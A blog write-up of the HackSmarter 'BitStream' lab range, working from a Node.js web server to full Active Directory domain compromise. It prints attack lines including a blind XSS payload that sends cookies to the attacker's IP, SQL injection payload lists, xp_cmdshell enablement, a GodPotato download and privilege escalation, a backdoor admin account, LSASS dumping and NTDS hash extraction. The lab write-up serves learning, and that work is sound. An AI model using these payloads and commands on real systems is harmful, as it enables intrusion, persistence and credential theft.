---
title: "A learning opportunity - BitStream (Range) (HackSmarter)"
date: 2026-12-19T01:48:00-08:00
draft: false
tags: ["hacksmarter", "windows", "linux", "web", "bitstream", "writeup"]
categories: ["Writeups"]
cover:
  image: "bitstream-01.png"
  relative: true
  alt: "BitStream box overview"
ShowToc: true
TocOpen: false
---
Internal access for BitStream employees only.

BitStream (HackSmarter)

**SUBNET 1** - WEB SERVER 10.0.0.0/24

**SUBNET 2**- SQL, WORKSTATION, FILE SHARE 10.0.1.0/24

**SUBNET 3** - DC01 - 10.0.2.0/24 

```
```BitStream is a cloud storage provider that hosts sensitive data for enterprise clients. They have segmented their internal Active Directory environment (bitstream.hsm) and requested a full penetration test of their environment.

You have been provided with VPN access to their Active Directory environment.
```
## Portscan
```
Open 10.0.0.5:22
Open 10.0.0.5:80
```

```jsx
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 af:8b:3a:b0:de:5e:25:97:3f:d3:44:82:57:7c:a6:dc (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBOu8w6hAZ8mIduHLD7/hJQ6cSx59H785UijlTdTSNBU03hZC78cjpHr79C6fgLWkzMnkRHp9dmXflB+RieP9bIM=
|   256 1d:91:d8:d3:19:0f:04:e3:56:2e:ee:23:2d:e8:9e:6a (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDtPB1qHHSrpqekK2+Fsc7TDJfuUhqfBq2dVHG1WXVgQ
80/tcp open  http    syn-ack ttl 62 Node.js (Express middleware)
|_http-title: BitStream Storage - Corporate Cloud Solutions
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 2.6.32 - 3.13 (96%), Android 10 - 12 (Linux 4.14 - 4.19) (96%), Linux 3.2 - 4.14 (96%), Linux 4.15 - 5.19 (96%), Linux 2.6.32 - 3.10 (96%), Linux 4.15 (96%), Linux 5.4 - 5.15 (95%), Linux 2.6.32 - 3.5 (93%), HP P2000 G3 NAS device (93%), Android 9 - 11 (Linux 4.9 - 4.14) (93%)
No exact OS matches for host (test conditions non-ideal).
```

OpenSSH 9.6p1 Ubuntu 3ubuntu13.16

Node.js (Express middleware)

Our original landing page.

![](bitstream-02.png)


We find an admin console.

![](bitstream-03.png)

Here's an employee login.

![](bitstream-04.png)

Tried random credentials.

![](bitstream-05.png)

Seeing how the burp request looks. I tried a possible LFI with this, even though I don't think that's how it works.

![](bitstream-06.png)


![](bitstream-07.png)

Error parameter at the top off the screen is reflecting whatever we type. It checks something on the backend and it reflected Invalid Credentials. But we were able to type whatever we wanted, and it showed up.

1. Tried JavaScript XSS
2. SSTI Injection
3. SQL Injection

Now in `/quote`

![](bitstream-08.png)

Just searching around a bit no go.
![](bitstream-09.png)

These were the payloads that I tried to use for the SQL injection on the page.

```jsx
'
''
`
``
,
"
""
/
//
\
\\
;
' or "
-- or # 
' OR '1
' OR 1 -- -
" OR "" = "
" OR 1 = 1 -- -
' OR '' = '
'='
'LIKE'
'=0--+
 OR 1=1
' OR 'x'='x
' AND id IS NULL; --
'''''''''''''UNION SELECT '2
%00
/*…*/ 
+  addition, concatenate (or space in url)
||  (double pipe) concatenate
%  wildcard attribute indicator

@variable local variable
@@variable global variable
```

I thought I had checked for all vulnerabilities in XSS but I guess not..

I ended up having to look for a write-up, and figure out the next step.

0xb0b’s [write-up](https://0xb0b.gitbook.io/writeups/hack-smarter-labs/2026/bitstream) used a blind XSS in the quote parameters, they used a technique to try to download a file that matched the area that is was in.

We set a python server that had no files, it didn’t matter though, because we are just trying to see if we are getting a request from the server.

We can use this command here to try and reach out!

```jsx
<body onload="new Image().src='http://192.168.211.2/company_name'">
```

![](bitstream-10.png)

We found the vulnerable area, because our terminal told us that a GET request from the requirements box came to us.

![](bitstream-11.png)

The reason this works??

This is from brokep github!  It looks Blind XSS is a good idea if you believe someone is reviewing the quotes, in this case, it actually tells us that someone is going to review our quotes.

[https://github.com/brokep/XSS-Payloads](https://github.com/brokep/XSS-Payloads)

![](bitstream-12.png)

When we use this command, we will be able to grab the cookies from whoever had opened the file! 

```jsx
<body onload="new Image().src='http://192.168.211.2?c='+document['coo'+'kie'];">
```

![](bitstream-13.png)

We started a listener on port 80, and that allowed us to capture the cookie that was sent!

![](bitstream-14.png)

We can see that the from connection is actually 10.0.0.5.

![](bitstream-15.png)

We now have access as Joey! 

`joey@bitstream.hsm` 

![](bitstream-16.png)

We also have two new users to potentially move into, or just jot down.

tommy@bitstream.hsm

joey@bitstream.hsm

We see a message from Joey asking permission for monitors from Tommy, we can make an assumption that Tommy might be a manager, or supervisor, or something of that nature.

![](bitstream-17.png)

Found a shared folder to possibly look at later.

![](bitstream-18.png)

Had to look this up in the write-up again, but, we found an IDOR issue, which was in the messages section of the URL. We can edit the message to view messages that aren’t even in our inbox! They don’t have any specific permissions to view these messages.

![](bitstream-19.png)

We found an sql user! 

 sql_svc:[REDACTED]

How can we get over to the SQL server? We need to somehow either remote in? Or get a shell here?

I wanted to check and see if we can figure out what service of SQL is running, or what type..

I used an nmap port scan, with -Pn because Windows is going to drop our pings.

![](bitstream-20.png)

We can see the service is running mysql on port 3306! 

Let’s try a remote connection..

`mysql -h <host_ip_or_domain> -P <port> -u <username> -p <database_name>`

Maybe it has a Microsoft SQL Server?

![](bitstream-21.png)

Yeah it does.

![](bitstream-22.png)

We used impacket to go ahead and try to connect to the mssql server remotely. 

```
impacket-mssqlclient sql_svc:'[REDACTED]'@10.0.1.7
```

We decided a try command in order to reveal any information, and that we can perform commands.

```
select @@version
```

![](bitstream-23.png)

We used this command to reveal all databases in our SQL server

```
select name from master..sysdatabases
```

![](bitstream-24.png)

We then query a database with the USE db_name; to look at a certain database, one we may find interesting.

```
USE msdb;
```

![](bitstream-25.png)

I got confused once logging in which database I should try to use. So I took the master Google and asked for the default database types.

![](bitstream-26.png)

We decided to stop looking for users for a bit because we probably can just execute a command! 

We decided to use the MSSQL syntax to enable the xp_cmdshell and to start executing the commands via the MSSQL server.

```
-- Allow advanced options to be changed
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;

-- Enable xp_cmdshell
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

![](bitstream-27.png)

After that, we ran a command as a proof of concept that it worked, which it did!

![](bitstream-28.png)

My thought process at this point is.. should we get a reverse shell going?

Decided to use a PowerShell base64 command to reach out to our attack machine and possibly get a shell as the server, or whatever user is running the server. Screenshot from revshells.com

![](bitstream-29.png)

Starting up our listener on Port 4444.

![](bitstream-30.png)

And we got a shell! as the user `mssql$sqlexpress`.

We ran the `whoami /all` to test and see what our user can do! 

![](bitstream-31.png)

I see something juicy already → the `SeImpersonatePrivilege`

But let’s keep going..

What other users are on our current system?

![](bitstream-32.png)

We see `bob` and `Administrator`.

After further  enumeration, we saw that there wasn’t really anything obvious off the bat. We could have ran a enumeration script, but I saw `SeImpersonatePrivilege` and decided to go from there.

We decided to make a temp directory in C:\ so we can write to something.

GodPotato allows you to abuse SeImpersonatePrivilege to elevate NT Authority/SYSTEM.

We then have complete control of this server.

The command we used to download GodPotato from out attack machine was..

```
iwr -uri http://192.168.211.2/GodPotato-NET4.exe -o godpotato.exe
```

The syntax to check and see if the cmd works I used was.. 

```
.\godpotato.exe -cmd "cmd /c whoami /all"
```

And then we saw we are now NT AUTHORITY/SYSTEM!

![](bitstream-33.png)

![](bitstream-34.png)

We decided to create an account for persistence named `AJ` and then we are going to give that user Administrator privileges.

```jsx
.\godpotato.exe -cmd "cmd /c net user AJ [REDACTED] /add"
```

![](bitstream-35.png)

We then used godpotato to add that account as an Administrator.

```jsx
.\godpotato.exe -cmd "cmd /c net localgroup administrators AJ /add"
```

![](bitstream-36.png)

I believe RDP is enabled by default for administrative accounts on Windows, so we tried to use remmina.

![](bitstream-37.png)

And we were successful!

![](bitstream-38.png)

Let’s try mimikatz!

NO GOOD!

You can actually dump LSASS from Task Manager apparently!

![](bitstream-39.png)

We then went to evil-winRM so we can begin downloading the file.

![](bitstream-40.png)

We attempted to use `pypykatz` on this file, but it didn’t show anything?

![](bitstream-41.png)

I ended up having to look through a[ walkthrough](https://0xb0b.gitbook.io/writeups/hack-smarter-labs/2026/bitstreamhttps://0xb0b.gitbook.io/writeups/hack-smarter-labs/2026/bitstream) once again, but this time… we finally figured it out!

We had to use KVC_Forensics, because the pypykatz tool did not work with the newest Windows 2025 Server.

- REMEMBER TO USE —reveal-secrets flag, because without it, it did not show me the NT hash.

```jsx
./KvcForensic_static --analyze-dump \
    --input lsass.dmp \
    --output result.txt \
    --templates KvcForensic.json \
    --format both --full --reveal-secrets
```

![](bitstream-42.png)

We finally get a hash. OMG!

We run a hashcat with the mode of 1000.

```jsx
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt
```

![](bitstream-43.png)

We got bob’s password!

I believe in order to reach DC01, we might need to pivot into the internal network because DC01 does not seem to be reachable. 

I believe we need to use Ligolo-ng for this.

Creating the agent and adding that to our Folder.

`agent.exe`

---

I  reattempted this range after a week or two. 

We grabbed a DC hash a different way, through reg saves on HKLM Security, System, and Sam.

![](bitstream-44.png)

We enumerated users on the DC after creating a ligolo proxy on the wkst.bistream.hsm to reach the DC.

If you have any questions about ligolo, let me know. I'll be happy to explain

We used 

```
nxc smb DC01.bistream.hsm -u 'bob' -p '[REDACTED]' --rid-brute
```
![](bitstream-45.png)

We enumerated bloodhound with `bloodyAD`.

```
bloodyAD -d DOMAIN -u USER -p PASSWORD -i DC-IP get bloodhound
```

Checked Adminstrators on the DC.
![](bitstream-46.png)

Checked kerberoastable users, we found one! Eddie.

![](bitstream-47.png)

Here's our plaintext password that we can use later.

![](bitstream-48.png)

Looks like eddie has winRM on other wkst.

![](bitstream-49.png)

We were able to winRM in. 

No privs, all checks done with basic enumeration including winPEAS and PowerUP.

I decided as a last ditch effort to check saved passwords in Microsoft Edge and we found one!

Luisa.

![](bitstream-50.png)

We used bloodyAD again to check for writable objects. I like to do this when I get a new user.

```
bloodyAD --host 10.0.2.5 -d bitstream.hsm -u 'Luisa' -p [PASSWORD] get writable
```

![](bitstream-51.png)

We found a user James. We changed the password.

![](bitstream-52.png)

We go check James' permissions on `share`, one of the final machines in the subnet.

![](bitstream-53.png)

We find an interesting file, AD-backup? That probably requires credentials in a powershell file.

![](bitstream-54.png)

Oh we find a good password! A service account.

![](bitstream-55.png)


I checked for authentication and checked the shares. We actually have a lot of access so I just tried to dump NTDS.dit for the hashes.

![](bitstream-56.png)

```
nxc smb DC01.bitstream.hsm -u 'svc_backup' -p '[REDACTED]' --ntds
```

That'll give us the Administrator account when it works. And all the NTLM hashes that reside on the DC.

![](bitstream-57.png)

And we have owned the Range!

GOOD GAME!!!!!!!

